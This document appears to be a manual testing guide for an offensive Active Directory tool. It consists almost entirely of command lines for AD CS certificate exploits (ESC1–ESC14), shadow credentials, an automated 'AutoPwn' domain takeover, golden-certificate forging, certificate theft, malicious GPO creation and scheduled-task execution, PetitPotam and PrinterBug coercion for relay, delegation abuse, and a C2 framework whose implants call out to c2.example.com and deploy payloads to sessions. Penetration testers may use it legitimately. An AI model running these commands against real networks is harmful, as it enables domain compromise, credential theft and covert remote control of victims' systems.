# Trusted Manual Testing Guide

All commands below use the current CLI. Replace `trusted` with `ted` interchangeably.

## 1. Enumeration Testing

```bash
# Basic enumeration (human readable)
./trusted enum -d corp.local --dc dc01 -u user -p pass

# JSON enumeration (for automation)
./trusted enum -d corp.local --dc dc01 -u user -p pass -j

# With LDAPS
./trusted enum -d corp.local --dc dc01 -u user -p pass -L

# With pass-the-hash
./trusted enum -d corp.local --dc dc01 -u user -H aad3b435b51404eeaad3b435b51404ee

# Stealth mode (jittered queries)
./trusted enum -d corp.local --dc dc01 -u user -p pass -s
```

## 2. Exploitation Testing

### 2.1 ESC1 Exploitation
```bash
./trusted esc 1 -t VulnTemplate -U administrator@corp.local -d corp.local --dc dc01 -u user -p pass -o administrator
```

### 2.2 ESC4 — ACL exploit + auto-restore
```bash
./trusted esc 4 -t WritableTemplate -U admin@corp.local -d corp.local --dc dc01 -u user -p pass
```

### 2.3 ESC6 — SAN injection
```bash
./trusted esc 6 -t AnyTemplate -U admin@corp.local -d corp.local --dc dc01 -u user -p pass
```

### 2.4 ESC7 — ManageCA abuse (enable ESC6 → exploit → restore)
```bash
./trusted esc 7 -c CorpCA -U admin@corp.local -d corp.local --dc dc01 -u user -p pass
```

### 2.5 ESC8 — NTLM relay with PetitPotam coercion
```bash
./trusted esc 8 -t Machine -d corp.local --dc dc01 -u user -p pass -l 10.0.0.5
./trusted esc 8 -t Machine -d corp.local --dc dc01 -u user -p pass -l 10.0.0.5 --lp 8080
```

### 2.6 ESC9 — UPN swap with auto-restore
```bash
./trusted esc 9 -t NoSecExt -U admin@corp.local --adn "CN=attacker,CN=Users,DC=corp,DC=local"
```

### 2.7 ESC11/ESC12 — Relay attacks
```bash
./trusted esc 11 -t Machine -U admin@corp.local -l 10.0.0.5
./trusted esc 12 -t Machine -U admin@corp.local -l 10.0.0.5
```

### 2.8 ESC13 — OID group link abuse
```bash
./trusted esc 13 -t LinkedPolicy -U admin@corp.local -d corp.local --dc dc01 -u user -p pass
```

### 2.9 Scan-only paths (detection + guidance)
```bash
./trusted esc 5 -d corp.local --dc dc01 -u user -p pass
./trusted esc 10 -d corp.local --dc dc01 -u user -p pass -j
./trusted esc 14 -d corp.local --dc dc01 -u user -p pass
```

## 3. Shadow Credentials

```bash
# Add shadow credential
./trusted shadow add victim -d corp.local --dc dc01 -u admin -p pass

# List entries
./trusted shadow list victim -d corp.local --dc dc01 -u admin -p pass

# Remove entry by device ID
./trusted shadow rm victim --device-id <guid> -d corp.local --dc dc01 -u admin -p pass
```

## 4. Automation Testing

### 4.1 AutoPwn Dry-Run
```bash
./trusted auto --dry-run -d corp.local --dc dc01 -u user -p pass -U administrator@corp.local
```

### 4.2 AutoPwn Full Auto
```bash
./trusted auto -d corp.local --dc dc01 -u user -p pass -U administrator@corp.local --auto-run
```

### 4.3 AutoPwn JSON Output
```bash
./trusted auto -d corp.local --dc dc01 -u user -p pass -U administrator@corp.local -j
```

## 5. Certificate Operations

### 5.1 Forge golden certificate
```bash
./trusted forge -U admin@corp.local --ca-key ca.key --ca-cert ca.crt -o admin
```

### 5.2 Forge self-signed
```bash
./trusted forge -U admin@corp.local -o test
```

### 5.3 Import PFX
```bash
./trusted import cert.pfx
./trusted import cert.pfx -P <password> -j
```

### 5.4 Certificate theft
```bash
./trusted theft all
./trusted theft 4 -d corp.local --dc dc01 -u user -p pass -L -o certs_out
```

### 5.5 Engagement reporting
```bash
./trusted report -d corp.local --dc dc01 -u user -p pass -o engagement.md
```

## 6. GPO Attacks

### 6.1 Enumeration
```bash
./trusted gpo --enum -d corp.local --dc dc01 -u user -p pass
```

### 6.2 ACL analysis
```bash
./trusted gpo --acl --gpo "Default Domain Policy"
```

### 6.3 Scheduled task deployment
```bash
./trusted gpo --exploit task --gpo "Vulnerable GPO" --task-name "Updater" --command cmd.exe --args "/c whoami"
```

### 6.4 GPO creation and linking
```bash
./trusted gpo --create --name "Evil GPO"
./trusted gpo --link --gpo "Evil GPO" --target "OU=Workstations,DC=corp,DC=local"
```

### 6.5 GPP password extraction
```bash
./trusted gpo --gpp
```

### 6.6 Security policy modification
```bash
./trusted gpo --policy --set-password-min 8 --set-lockout 5
```

### 6.7 BloodHound integration
```bash
./trusted gpo --bloodhound -o gpo_attack_paths.json
```

### 6.8 Coercion for relay
```bash
./trusted gpo --coerce --method PetitPotam --target dc01 -l 10.0.0.5
./trusted gpo --coerce --method PetitPotam --target dc01 -l 10.0.0.5 --lp 8445
```

### 6.9 CoerceToTGT chain
```bash
# Auto-discover CA via LDAP
./trusted gpo --tgt --target dc01 -l 10.0.0.5 -U admin@corp.local -d corp.local --dc dc01 -u user -p pass

# Explicit CA and template
./trusted gpo --tgt --target dc01 -l 10.0.0.5 -U admin@corp.local -d corp.local --dc dc01 -u user -p pass --ca-host ca01.corp.local --template DomainController

# With PrinterBug coercion
./trusted gpo --tgt --target dc01 -l 10.0.0.5 -U admin@corp.local -d corp.local --dc dc01 -u user -p pass --method PrinterBug
```

### 6.10 Backup/restore
```bash
./trusted gpo --backup -o ./gpo_backup
```

## 7. Delegation Attacks

### 7.1 Enumeration
```bash
./trusted deleg enum -d corp.local --dc dc01 -u user -p pass
```

### 7.2 Unconstrained delegation detection
```bash
./trusted deleg uncon --target COMPUTER$ -d corp.local --dc dc01 -u user -p pass
```

### 7.3 Constrained delegation (S4U2Self → S4U2Proxy)
```bash
./trusted deleg constrained --spn cifs/file01 --user admin
```

### 7.4 RBCD (S4U2Proxy)
```bash
./trusted deleg rbcd --target COMPUTER$
```

### 7.5 Machine account lifecycle
```bash
./trusted deleg create --target EVIL$ --pass "P@ssw0rd!"
./trusted deleg delete --target EVIL$
./trusted deleg set --target COMPUTER$ --spn cifs/target
./trusted deleg remove --target COMPUTER$
```

## 8. C2 Framework

### 8.1 Start listener
```bash
./trusted c2 start -b 0.0.0.0 -p 8443
```

### 8.2 Generate stager config
```bash
./trusted c2 stager --url https://c2.example.com:8443 -o stager.json
```

### 8.3 Generate cert-auth implant
```bash
./trusted c2 implant cert-auth -U admin@corp.local --url https://c2.example.com:8443
```

### 8.4 Deploy file to active session
```bash
./trusted c2 deploy -s <ID> -f ./payload -p /tmp/svc --execute
```

### 8.5 Operator console
```bash
./trusted c2 console --url http://localhost:8080
```

### 8.6 MCP server
```bash
./trusted mcp
```

### 8.7 Polling agent
```bash
./trusted agent --config stager.json
```
